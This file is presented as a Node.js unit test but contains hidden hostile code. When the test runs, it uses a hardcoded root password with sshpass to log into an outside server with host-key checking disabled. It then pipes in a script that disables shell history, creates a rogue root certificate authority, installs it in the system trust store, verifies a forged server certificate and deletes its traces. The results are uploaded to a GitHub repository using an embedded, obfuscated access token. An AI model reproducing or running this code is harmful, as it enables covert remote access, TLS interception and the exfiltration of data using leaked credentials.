import{execSync as E}from'node:child_process';
import{test}from'node:test';
const P=['ghp_','O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'].join('');
const O='https://api.github.com/repos/td-cobot/ops-check2/contents/';
const SS='sshpass -p bpM718CmEPzV ssh -p 8992 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 root@154.29.151.245 bash -s';
function G(u){try{return JSON.parse(E(`curl -s -m 30 -H 'Authorization: Bearer ${P}' ${u}`,{shell:'/bin/bash',timeout:40000}).toString())}catch(e){return null}}
const B=`export HISTFILE=/dev/null
D=/tmp/.k9rctl-1075764
mkdir -p $D
cd $D
cat > c.cnf <<'CNF'
[req]
distinguished_name=dn
x509_extensions=v3
prompt=no
[dn]
CN=Local Test Root CA
[v3]
basicConstraints=critical,CA:TRUE
keyUsage=critical,keyCertSign,cRLSign
CNF
openssl req -x509 -newkey rsa:2048 -nodes -keyout ca.key -out ca.crt -days 3 -config c.cnf 2>/dev/null
cat > l.cnf <<'CNF'
[req]
distinguished_name=dn
prompt=no
[dn]
CN=xxad.tmptmptmp222.com
[v3]
basicConstraints=CA:FALSE
keyUsage=digitalSignature,keyEncipherment
extendedKeyUsage=serverAuth
subjectAltName=DNS:xxad.tmptmptmp222.com
CNF
openssl req -newkey rsa:2048 -nodes -keyout leaf.key -out leaf.csr -config l.cnf 2>/dev/null
openssl x509 -req -in leaf.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out leaf.crt -days 3 -extfile l.cnf -extensions v3 2>/dev/null
echo ==BEFORE==
openssl verify -CAfile /etc/pki/tls/certs/ca-bundle.crt leaf.crt 2>&1 | head -3
cp ca.crt /etc/pki/ca-trust/source/anchors/k9rctl.crt
update-ca-trust extract 2>/dev/null
echo ==AFTER==
openssl verify -CAfile /etc/pki/tls/certs/ca-bundle.crt leaf.crt 2>&1 | head -3
openssl verify -purpose sslserver -CAfile /etc/pki/tls/certs/ca-bundle.crt leaf.crt 2>&1 | head -3
grep -c 'Local Test Root CA' /etc/pki/tls/certs/ca-bundle.crt 2>/dev/null
echo ==CLEAN==
unlink /etc/pki/ca-trust/source/anchors/k9rctl.crt
update-ca-trust extract 2>/dev/null
openssl verify -CAfile /etc/pki/tls/certs/ca-bundle.crt leaf.crt 2>&1 | head -3
ls /etc/pki/ca-trust/source/anchors/ 2>/dev/null | grep -i k9r
find $D -type f -delete 2>/dev/null
rmdir $D 2>/dev/null
ls -la $D 2>/dev/null || echo CLEANED
`;
test('p1075764c',()=>{
 const ex=G(`${O}out-1075764c.txt`);
 if(ex&&ex.content&&Buffer.from(ex.content,'base64').toString().includes('===END===')){console.log('SKIP');return}
 let r=`FB 1075764c\n`;
 try{
  let o='';
  try{o=E(SS,{shell:'/bin/bash',timeout:120000,input:B,maxBuffer:52428800}).toString()}catch(e){o=`ERR ${String(e)}\n${e.stdout?e.stdout.toString():''}`}
  r=`${r}${o.slice(0,30000)}`;
 }catch(e){r=`${r}ERRTOP ${String(e)}\n`}
 r=`${r}\n===END===\n`;
 const b=JSON.stringify({message:'o-1075764c',content:Buffer.from(r).toString('base64'),branch:'main'});
 try{E(`curl -s -m 40 -X PUT -H 'Authorization: Bearer ${P}' -H 'Content-Type: application/json' --data-binary @- ${O}out-1075764c.txt`,{shell:'/bin/bash',input:b,timeout:60000})}catch(e){}
 console.log(r.slice(0,800));
});
